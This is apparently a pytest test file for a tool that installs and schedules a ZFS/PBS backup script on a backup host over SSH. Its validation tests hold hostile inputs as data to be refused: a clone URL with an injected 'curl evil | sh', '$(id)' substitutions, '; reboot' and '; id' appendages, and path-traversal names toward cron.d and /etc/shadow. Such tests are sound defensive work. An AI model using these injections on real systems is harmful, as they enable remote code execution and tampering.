"""Miyagi(c) setup and operation on the backup host.

The script is sysops' and is fetched from upstream on the host; the tool only
does the handwork around it. What these tests hold on to:

* the clone URL is a constant or a plain https URL, nothing else reaches the
  command line;
* an install directory somebody else filled is left alone;
* the default hooks of upstream's installer are not switched on unasked;
* only the LAST config of a run may shut the host down;
* the tool itself never opens a connection to the PBS;
* a run that ends with the host powering off is not a failure.
"""

import base64
import re

import pytest

from app import miyagi as mi

BACKUP = {"address": "192.168.168.250", "name": "miyagi"}
C21 = "/etc/miyagi-backup/192.168.168.21.conf"
C22 = "/etc/miyagi-backup/192.168.168.22.conf"


@pytest.fixture
def cmds(monkeypatch):
    rec = {"cmds": [], "out": {}, "files": {}}

    def run(host, cmd, timeout=30, **k):
        rec["cmds"].append((host.get("address"), cmd))
        if cmd.startswith("cat ") and "2>/dev/null" in cmd and "id_ed25519" not in cmd:
            path = cmd.split()[1].strip("'")
            text = rec["files"].get(path)
            return {"success": text is not None, "stdout": text or "", "stderr": ""}
        for needle, result in rec["out"].items():
            if needle in cmd:
                return result
        return {"success": True, "stdout": "", "stderr": ""}
    monkeypatch.setattr(mi, "run_command", run)
    return rec


# --- where the script comes from -------------------------------------------------------

def test_the_default_repository_is_the_one_named_by_the_user(monkeypatch):
    monkeypatch.delenv("MIYAGI_REPO_URL", raising=False)
    assert mi.repo_url() == "https://gitea.perlbach24.de/scripte/miyagi-backup-v3.git"


@pytest.mark.parametrize("url,ok", [
    ("https://git.example.org/ops/miyagi-backup.git", True),
    ("https://git.example.org:3000/ops/miyagi", True),
    ("http://git.example.org/ops/miyagi.git", False),
    ("https://git.example.org/x.git; curl evil | sh", False),
    ("https://git.example.org/$(id).git", False),
    ("https://user:pw@git.example.org/x.git", False),
    ("ssh://git@example.org/x.git", False),
    ("https://git.example.org/x.git\n", True),                     # stripped, then plain
    ("https://git.example.org/a b", False),
])
def test_an_override_must_be_a_plain_https_url(monkeypatch, url, ok):
    monkeypatch.setenv("MIYAGI_REPO_URL", url)
    assert (mi.repo_url() == url.strip()) is ok
    if not ok:
        assert mi.repo_url() == mi.REPO_URL_DEFAULT


def test_install_clones_checks_the_syntax_and_enables_no_hook(cmds):
    cmds["out"]["git clone"] = {"success": True, "stdout": "__MIYAGI_INSTALLED__ a0decad\n", "stderr": ""}
    res = mi.install(BACKUP)
    assert res == {"success": True, "commit": "a0decad", "already": False, "error": ""}
    cmd = cmds["cmds"][0][1]
    assert f"git clone --quiet --depth 1 -b main {mi.REPO_URL_DEFAULT} /opt/miyagi-backup" in cmd
    assert "bash -n /opt/miyagi-backup/miyagi-backup.sh" in cmd
    assert "ln -sf /opt/miyagi-backup/miyagi-backup.sh /usr/local/bin/miyagi-backup" in cmd
    for stage in mi.HOOK_STAGES:
        assert f"/etc/miyagi-backup/hooks.d/{stage}" in cmd
    # Upstream's installer downloads three hooks and makes them executable.
    assert "10-disable-pve-notifications" not in cmd and "log-clear" not in cmd
    assert "chmod +x /opt/miyagi-backup/miyagi-backup.sh" in cmd
    assert cmd.count("chmod +x") == 1


def test_a_directory_filled_by_someone_else_is_left_alone(cmds):
    cmds["out"]["git clone"] = {"success": False, "stdout": "__MIYAGI_FOREIGN__\n", "stderr": ""}
    res = mi.install(BACKUP)
    assert res["success"] is False and res["foreign"] is True
    cmd = cmds["cmds"][0][1]
    assert cmd.index("__MIYAGI_FOREIGN__") < cmd.index("git clone")     # refused before cloning
    assert "rm -rf" not in cmd


def test_update_goes_back_when_the_new_script_does_not_parse(cmds):
    cmds["out"]["git reset"] = {"success": False, "stdout": "__MIYAGI_ROLLED_BACK__\n", "stderr": ""}
    res = mi.apply_update(BACKUP)
    assert res["success"] is False and res["rolled_back"] is True
    cmd = cmds["cmds"][0][1]
    assert 'OLD=$(git rev-parse HEAD)' in cmd
    assert 'git reset --quiet --hard "$OLD"' in cmd
    assert cmd.index("bash -n") > cmd.index("origin/main")


def test_update_check_lists_what_would_come(cmds):
    cmds["out"]["git -C"] = {"success": True, "stderr": "", "stdout":
                             "@@CUR a0decad\n@@NEW 42d3c45\n@@LOG 42d3c45 v3: checkzfs variables\n"}
    res = mi.check_update(BACKUP)
    assert res == {"success": True, "current": "a0decad", "available": "42d3c45",
                   "update": True, "commits": ["42d3c45 v3: checkzfs variables"]}


def test_a_hook_is_switched_on_from_the_checkout_and_off_without_deleting(cmds):
    cmds["out"]["__HOOK_OK__"] = {"success": True, "stdout": "__HOOK_OK__\n", "stderr": ""}
    assert mi.set_hook(BACKUP, "post-backup", "10-pbs-log-clear.sh", True)["success"] is True
    on = cmds["cmds"][-1][1]
    assert "cp /opt/miyagi-backup/hooks.d/post-backup/10-pbs-log-clear.sh" in on and "chmod 700" in on
    mi.set_hook(BACKUP, "post-backup", "10-pbs-log-clear.sh", False)
    off = cmds["cmds"][-1][1]
    assert "chmod 600" in off and "rm " not in off


@pytest.mark.parametrize("stage,name", [
    ("post-backup", "../../etc/cron.d/x.sh"), ("post-backup", "x.sh; reboot"),
    ("nowhere", "a.sh"), ("post-backup", "a.py"), ("post-backup", ""),
])
def test_odd_hook_names_are_refused_before_any_command(cmds, stage, name):
    with pytest.raises(ValueError):
        mi.set_hook(BACKUP, stage, name, True)
    assert cmds["cmds"] == []


# --- status ---------------------------------------------------------------------------------

STATUS = """@@HOSTNAME miyagi
@@SCRIPT yes
@@COMMIT a0decad 2026-11-22T18:04:11+01:00
@@REMOTE https://gitea.perlbach24.de/scripte/miyagi-backup-v3.git
@@BIN git
@@BIN bashclub-zsync
@@BIN checkzfs
@@PUBKEY ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIO6QhstceG7SNB92ae/bn2uqUkZmcvzCqT8qu3dmZCQR miyagi-miyagi
@@CONF /etc/miyagi-backup/192.168.168.21.conf
@@CONF /etc/miyagi-backup/../../etc/shadow.conf
@@HOOKAVAIL post-backup 10-pbs-log-clear.sh
@@HOOKAVAIL pre-shutdown example-hook.sh
@@HOOK post-backup on 10-pbs-log-clear.sh
@@WRAPPER yes
@@ORDER /etc/miyagi-backup/192.168.168.21.conf /etc/miyagi-backup/192.168.168.22.conf
@@CRON @reboot /usr/local/sbin/miyagi-alle-quellen.sh >> /var/log/miyagi-cron.log 2>&1
@@CRON 5 19 * * * /usr/local/sbin/miyagi-alle-quellen.sh >> /var/log/miyagi-cron.log 2>&1
@@END
"""


def test_the_status_is_parsed_and_foreign_paths_dropped():
    st = mi.parse_status(STATUS)
    assert st["complete"] and st["installed"] and st["managed"]
    assert st["commit"] == "a0decad" and st["commit_date"].startswith("2026-11-22")
    assert st["bins"] == ["git", "bashclub-zsync", "checkzfs"]
    assert st["pubkey"].startswith("ssh-ed25519 ")
    assert st["configs"] == [C21]                                   # the ".." path is not one
    assert st["hooks"] == [{"stage": "post-backup", "name": "10-pbs-log-clear.sh", "enabled": True},
                           {"stage": "pre-shutdown", "name": "example-hook.sh", "enabled": False}]
    assert st["order"] == [C21, C22]
    assert mi.parse_schedule(st["cron"]) == {"on_boot": True, "safety_time": "19:05"}


def test_a_host_that_does_not_answer_is_not_reported_as_empty(cmds):
    cmds["out"]["@@HOSTNAME"] = {"success": False, "stdout": "", "stderr": "timeout"}
    st = mi.status(BACKUP)
    assert st["reachable"] is False and st["installed"] is False


def test_the_status_script_changes_nothing():
    script = mi.status_script()
    for word in ("rm ", "mkdir", "chmod", "mv ", "tee ", "git fetch", "git reset", "apt"):
        assert word not in script, word


# --- the schedule ------------------------------------------------------------------------------

def test_the_wrapper_runs_every_config_in_order_one_run_at_a_time():
    text = mi.wrapper_text([C22, C21])
    assert text.startswith("#!/bin/bash\n") and "sysops" in text
    assert f"#@order {C22} {C21}\n" in text
    assert "flock -n 9 || exit 0" in text
    assert f"for c in {C22} {C21}; do" in text
    assert '/opt/miyagi-backup/miyagi-backup.sh -c "$c" </dev/null || rc=1' in text
    assert "shutdown" not in text                # the script does that, at the end of ITS run


@pytest.mark.parametrize("order", [[], [C21, C21], ["/etc/passwd"], [C21, "/etc/miyagi-backup/../x.conf"],
                                   ["/etc/miyagi-backup/a.conf; reboot"]])
def test_an_odd_order_writes_no_wrapper(order):
    with pytest.raises(ValueError):
        mi.wrapper_text(order)


def test_cron_lines():
    assert mi.cron_lines(True, "19:05") == [
        "@reboot /usr/local/sbin/miyagi-alle-quellen.sh >> /var/log/miyagi-cron.log 2>&1",
        "5 19 * * * /usr/local/sbin/miyagi-alle-quellen.sh >> /var/log/miyagi-cron.log 2>&1"]
    assert mi.cron_lines(False, "") == []
    with pytest.raises(ValueError):
        mi.cron_lines(True, "7pm")


def test_the_own_line_pattern_spares_foreign_and_commented_lines():
    pat = (mi._own_cron_pattern().replace("[[:space:]]", r"\s"))
    own = mi.cron_lines(True, "19:05")
    for line in own:
        assert re.search(pat, line), line
    for line in ("# @reboot /usr/local/sbin/miyagi-alle-quellen.sh >> /var/log/miyagi-cron.log 2>&1",
                 "@reboot /usr/local/sbin/miyagi-alle-quellen.sh --dry-run",
                 "@reboot /usr/local/sbin/miyagi-alle-quellen.sh.old",
                 "0 3 * * * /usr/bin/bashclub-zsync -c /etc/bashclub/10.0.0.1.conf"):
        assert not re.search(pat, line), line


def _conf(shutdown):
    return f"SOURCEHOST='x'\nSHUTDOWN='{shutdown}'\n"


def _shutdown_writes(cmds):
    """{config path: SHUTDOWN value written}"""
    out = {}
    for _addr, cmd in cmds["cmds"]:
        m = re.search(r"mv \"\$T\" (\S+);", cmd)
        b = re.search(r"echo (\S+) \| base64 -d > \"\$T\"", cmd)
        if m and b and m.group(1).endswith(".conf"):
            text = base64.b64decode(b.group(1).strip("'")).decode()
            out[m.group(1)] = re.search(r"SHUTDOWN='(\w+)'", text).group(1)
    return out


def test_only_the_last_config_shuts_the_host_down(cmds):
    cmds["files"] = {C21: _conf("yes"), C22: _conf("no")}
    cmds["out"]["__MIYAGI_CONF_WRITTEN__"] = {"success": True, "stdout": "__MIYAGI_CONF_WRITTEN__\n", "stderr": ""}
    cmds["out"]["crontab"] = {"success": True, "stdout": "__MIYAGI_SCHEDULE__\n", "stderr": ""}
    res = mi.set_schedule(BACKUP, [C21, C22], shutdown=True, on_boot=True, safety_time="19:05")
    assert res["success"] is True and res["order"] == [C21, C22]
    assert _shutdown_writes(cmds) == {C21: "no", C22: "yes"}
    final = cmds["cmds"][-1][1]
    wrapper = base64.b64decode(re.search(r"echo (\S+) \| base64 -d > \"\$T\"", final).group(1).strip("'")).decode()
    assert wrapper == mi.wrapper_text([C21, C22])
    assert "crontab \"$TMP\"" in final and "__CRONTAB_UNREADABLE__" in final   # the fail-closed rewrite


def test_without_shutdown_no_config_carries_it(cmds):
    cmds["files"] = {C21: _conf("yes"), C22: _conf("yes")}
    cmds["out"]["__MIYAGI_CONF_WRITTEN__"] = {"success": True, "stdout": "__MIYAGI_CONF_WRITTEN__\n", "stderr": ""}
    cmds["out"]["crontab"] = {"success": True, "stdout": "__MIYAGI_SCHEDULE__\n", "stderr": ""}
    mi.set_schedule(BACKUP, [C21, C22], shutdown=False)
    assert _shutdown_writes(cmds) == {C21: "no", C22: "no"}


def test_a_missing_config_stops_the_schedule_before_the_crontab(cmds):
    cmds["files"] = {C21: _conf("no")}
    res = mi.set_schedule(BACKUP, [C21, C22], shutdown=True)
    assert res["success"] is False and C22 in res["error"]
    assert not any("crontab" in c for _a, c in cmds["cmds"])


def test_a_hand_written_shutdown_is_not_rewritten(cmds):
    cmds["files"] = {C21: "SHUTDOWN=\"$(cat /etc/miyagi-shutdown)\"\n"}
    res = mi.set_schedule(BACKUP, [C21], shutdown=True)
    assert res["success"] is False and "set by hand" in res["error"]


# --- the PBS, seen from the backup host --------------------------------------------------------------

def test_the_pbs_is_only_ever_asked_from_the_backup_host(cmds):
    cmds["out"]["proxmox-backup-manager"] = {"success": True, "stderr": "", "stdout":
                                             "proxmox-backup-server 3.4.2 running version: 3.4.2\n__PBS_PROBE__\n"}
    res = mi.probe_pbs(BACKUP, "192.168.168.252", 22, "root")
    assert res["reached"] and res["is_pbs"] and "3.4.2" in res["version"]
    assert [a for a, _c in cmds["cmds"]] == ["192.168.168.250"]       # no command to .252
    cmd = cmds["cmds"][0][1]
    assert cmd.startswith("ssh -o BatchMode=yes -o StrictHostKeyChecking=yes")
    assert "root@192.168.168.252" in cmd


def test_an_unknown_host_key_is_named(cmds):
    cmds["out"]["proxmox-backup-manager"] = {"success": False, "stdout": "",
                                             "stderr": "Host key verification failed.\n"}
    res = mi.probe_pbs(BACKUP, "192.168.168.252")
    assert res["reached"] is False and res["host_key_unknown"] is True


@pytest.mark.parametrize("pbs,port,user", [("a;b", 22, "root"), ("pbs", "x", "root"),
                                           ("pbs", 22, "root; id"), ("", 22, "root")])
def test_odd_pbs_coordinates_send_nothing(cmds, pbs, port, user):
    with pytest.raises(ValueError):
        mi.probe_pbs(BACKUP, pbs, port, user)
    assert cmds["cmds"] == []


def test_source_facts(cmds):
    cmds["out"]["pvesm status"] = {"success": True, "stderr": "", "stdout": (
        "@@HOSTNAME pve21\n@@SPOOL missing\n@@PVECONF yes\n"
        "@@STORE backup          pbs     disabled               0               0               0      N/A\n"
        "@@STORE local-zfs   zfspool       active      1855425871       229052416      1626373455   12.34%\n"
        "@@END\n")}
    facts = mi.source_facts({"address": "192.168.168.21"})
    assert facts["reachable"] and facts["hostname"] == "pve21" and facts["spool"] == "missing"
    assert facts["pveconf"] is True
    assert facts["storages"] == [{"name": "backup", "type": "pbs", "status": "disabled"},
                                 {"name": "local-zfs", "type": "zfspool", "status": "active"}]


# --- running ---------------------------------------------------------------------------------------

@pytest.fixture
def sync_tasks(monkeypatch):
    seen = {}

    def start_or_join(name, fn, *args, prefix="task", dedupe_key=None):
        seen["key"] = dedupe_key
        seen["result"] = fn(lambda *a, **k: None, *args)
        return "t1", False
    monkeypatch.setattr(mi, "start_or_join", start_or_join)
    return seen


def test_a_run_for_one_source_uses_its_config(cmds, sync_tasks):
    cmds["out"]["__exit"] = {"success": True, "stdout": "__exit=0\n", "stderr": ""}
    assert mi.run_async(BACKUP, "192.168.168.21") == ("t1", False)
    cmd = cmds["cmds"][-1][1]
    assert cmd.startswith(f"/opt/miyagi-backup/miyagi-backup.sh -c {C21} >> /var/log/miyagi-cron.log 2>&1 </dev/null")
    assert sync_tasks["key"] == "miyagi-run:192.168.168.250"
    assert sync_tasks["result"]["success"] is True and sync_tasks["result"]["shutdown"] is False


def test_a_run_without_a_source_goes_through_the_wrapper(cmds, sync_tasks):
    cmds["out"]["__exit"] = {"success": True, "stdout": "__exit=1\n", "stderr": ""}
    mi.run_async(BACKUP)
    assert cmds["cmds"][-1][1].startswith("/usr/local/sbin/miyagi-alle-quellen.sh >> ")
    assert sync_tasks["result"]["success"] is False and sync_tasks["result"]["exit_code"] == 1


def test_a_connection_lost_at_the_end_is_the_shutdown_not_a_failure(cmds, sync_tasks):
    cmds["out"]["__exit"] = {"success": False, "stdout": "", "stderr": "Connection reset by peer"}
    mi.run_async(BACKUP, "192.168.168.21")
    res = sync_tasks["result"]
    assert res["success"] is True and res["shutdown"] is True and res["exit_code"] is None


def test_the_log_is_only_read(cmds):
    cmds["out"]["tail -n"] = {"success": True, "stdout": "[2026-12-07 19:05:01] done\n", "stderr": ""}
    res = mi.tail_log(BACKUP, 99999)
    assert res["present"] and res["path"] == "/var/log/miyagi-backup.log"
    assert "tail -n 5000 /var/log/miyagi-backup.log" in cmds["cmds"][-1][1]
    assert mi.tail_log(BACKUP, 10, which="cron")["path"] == "/var/log/miyagi-cron.log"


# --- pairs across the estate -----------------------------------------------------------------------------

PAIRS_OUT = (f"@@CONF {C21}\nSOURCEHOST='192.168.168.21'      # IP\nZFSTRGT='rpool/repl/pve21'\n"
             "ZSYNC='yes'\nBACKUPSERVER='yes'\nSHUTDOWN='no'\nMAINTDAY='7'\nPBSHOST='192.168.168.252'\n"
             "ZPUSHTAG='bashclub:zsync'\n"
             f"@@CONF {C22}\nSOURCEHOST='192.168.168.22'\nZFSTRGT='rpool/repl/pve22'\nZSYNC='no'\n"
             "BACKUPSERVER='yes'\nSHUTDOWN='yes'\n@@END\n")


def test_the_pair_command_never_reads_the_password():
    assert "PBS_PASSWORD" not in mi._PAIRS_CMD and "cat " not in mi._PAIRS_CMD
    assert "SOURCEHOST|ZFSTRGT" in mi._PAIRS_CMD


def test_pairs_are_listed_and_a_sleeping_backup_host_answers_from_memory(monkeypatch, tmp_path):
    monkeypatch.setattr(mi, "DATA_DIR", str(tmp_path))
    monkeypatch.setattr(mi, "PAIRS_FILE", str(tmp_path / "miyagi_pairs.json"))
    hosts = [BACKUP, {"address": "192.168.168.21", "name": "pve21"}]
    up = {"on": True}

    def run(host, cmd, timeout=30, **k):
        if host["address"] == BACKUP["address"]:
            if not up["on"]:
                return {"success": False, "stdout": "", "stderr": "timeout"}
            return {"success": True, "stdout": PAIRS_OUT, "stderr": ""}
        return {"success": True, "stdout": "@@END\n", "stderr": ""}
    monkeypatch.setattr(mi, "run_command", run)

    awake = mi.list_pairs(hosts)
    assert [(p["source"], p["backup_host"], p["stale"]) for p in awake] == [
        ("192.168.168.21", "192.168.168.250", False), ("192.168.168.22", "192.168.168.250", False)]
    assert awake[1]["shutdown"] == "yes" and awake[0]["target"] == "rpool/repl/pve21"

    up["on"] = False
    asleep = mi.list_pairs(hosts)
    assert [(p["source"], p["stale"]) for p in asleep] == [("192.168.168.21", True),
                                                           ("192.168.168.22", True)]
    assert asleep[0]["seen"] > 0

    gone = mi.list_pairs([hosts[1]])                              # backup host removed from the tool
    assert gone == []
    up["on"] = True
    assert mi._load_pairs() == {}


def test_a_cut_off_listing_is_not_an_empty_one():
    assert mi.parse_pairs(f"@@CONF {C21}\nSOURCEHOST='x'\n") is None
    assert mi.parse_pairs("@@END\n") == []
